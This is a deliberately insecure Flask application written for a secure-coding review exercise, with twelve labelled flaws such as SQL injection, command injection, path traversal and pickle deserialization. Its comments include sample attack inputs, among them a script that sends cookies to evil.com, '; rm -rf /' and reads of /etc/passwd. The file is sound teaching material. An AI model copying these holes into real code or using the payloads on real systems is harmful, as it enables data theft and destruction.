# vulnerable_app.py
# This is a DELIBERATELY INSECURE Flask web application
# Written for Task 3 — Secure Coding Review (CodeAlpha Internship)
# Saad Lodhi
#
# PURPOSE: This file exists ONLY to demonstrate common security
# vulnerabilities for educational auditing purposes.
# DO NOT deploy this code anywhere.

import sqlite3
import subprocess
import os
import hashlib
import pickle
from flask import Flask, request, render_template_string, redirect, session

app = Flask(__name__)

# VULNERABILITY 1: Hardcoded secret key — anyone who reads this source
# code can forge session cookies
app.secret_key = "admin123"

# VULNERABILITY 2: Hardcoded database credentials
DB_HOST     = "localhost"
DB_USER     = "root"
DB_PASSWORD = "password123"
DB_NAME     = "users_db"

# VULNERABILITY 3: Debug mode on in production — exposes full stack
# traces and an interactive debugger to anyone who causes an error
DEBUG_MODE = True


def get_db():
    conn = sqlite3.connect("users.db")
    return conn


# ── VULNERABILITY 4: SQL Injection ──────────────────────────────────
# User input is directly concatenated into the SQL query with no
# parameterization. An attacker can input:  ' OR '1'='1  to dump all
# users, or '; DROP TABLE users; --  to destroy the database.
@app.route("/login", methods=["POST"])
def login():
    username = request.form["username"]
    password = request.form["password"]

    conn = get_db()
    cursor = conn.cursor()

    # BAD: Direct string concatenation — SQL injection possible
    query = "SELECT * FROM users WHERE username='" + username + "' AND password='" + password + "'"
    cursor.execute(query)
    user = cursor.fetchone()

    if user:
        session["user"] = username
        return "Login successful"
    return "Invalid credentials"


# ── VULNERABILITY 5: Cross-Site Scripting (XSS) ─────────────────────
# User input is directly injected into HTML with no escaping.
# An attacker can submit: <script>document.location='http://evil.com/steal?c='+document.cookie</script>
# and steal every visitor's session cookie.
@app.route("/search")
def search():
    query = request.args.get("q", "")

    # BAD: Unsanitized user input rendered directly into HTML
    html = """
    <html><body>
    <h2>Search Results for: """ + query + """</h2>
    </body></html>
    """
    return render_template_string(html)


# ── VULNERABILITY 6: Command Injection ──────────────────────────────
# The user controls input that gets passed directly to the OS shell.
# An attacker can input:  ; cat /etc/passwd  or  ; rm -rf /
@app.route("/ping")
def ping():
    host = request.args.get("host", "")

    # BAD: User input passed directly to shell command
    result = subprocess.check_output("ping -c 1 " + host, shell=True)
    return result


# ── VULNERABILITY 7: Insecure File Read (Path Traversal) ────────────
# The user can navigate outside the intended directory using:
# ?file=../../etc/passwd  to read any file on the system.
@app.route("/read")
def read_file():
    filename = request.args.get("file", "")

    # BAD: No path validation — directory traversal possible
    with open("files/" + filename, "r") as f:
        return f.read()


# ── VULNERABILITY 8: Weak Password Hashing ──────────────────────────
# MD5 is cryptographically broken. It produces identical hashes for the
# same input (no salt), and hash tables / rainbow tables can reverse
# common passwords in seconds.
def hash_password(password):
    # BAD: MD5 is broken for password storage
    return hashlib.md5(password.encode()).hexdigest()


# ── VULNERABILITY 9: Insecure Deserialization ────────────────────────
# pickle.loads() on untrusted data allows arbitrary code execution.
# An attacker can craft a malicious pickle payload that runs any
# OS command when deserialized.
@app.route("/load_profile", methods=["POST"])
def load_profile():
    data = request.form.get("profile_data", "")

    # BAD: Deserializing untrusted user data with pickle
    profile = pickle.loads(data.encode("latin1"))
    return str(profile)


# ── VULNERABILITY 10: Sensitive Data Exposure ────────────────────────
# Stack traces, user data, and internal paths are returned directly
# to the client in error responses — gives attackers a map of the app.
@app.route("/user/<user_id>")
def get_user(user_id):
    try:
        conn = get_db()
        cursor = conn.cursor()
        # BAD: Also SQL injection here
        cursor.execute("SELECT * FROM users WHERE id=" + user_id)
        user = cursor.fetchone()
        # BAD: Returns full database row including password hash
        return str(user)
    except Exception as e:
        # BAD: Full exception detail exposed to client
        return "Error: " + str(e), 500


# ── VULNERABILITY 11: No CSRF Protection ────────────────────────────
# State-changing operations (transfers, deletes) accept POST requests
# from any origin with no token validation.
@app.route("/transfer", methods=["POST"])
def transfer_money():
    amount    = request.form["amount"]
    recipient = request.form["recipient"]
    # BAD: No CSRF token check — any website can trigger this
    # just by tricking the logged-in user into visiting a malicious page
    return f"Transferred {amount} to {recipient}"


# ── VULNERABILITY 12: Missing Authentication Check ──────────────────
# This admin panel has no authentication — anyone who knows the URL
# can access it.
@app.route("/admin/users")
def admin_users():
    # BAD: No login check whatsoever
    conn = get_db()
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users")
    return str(cursor.fetchall())


if __name__ == "__main__":
    # BAD: Debug mode exposes Werkzeug debugger (remote code execution)
    app.run(debug=DEBUG_MODE, host="0.0.0.0")
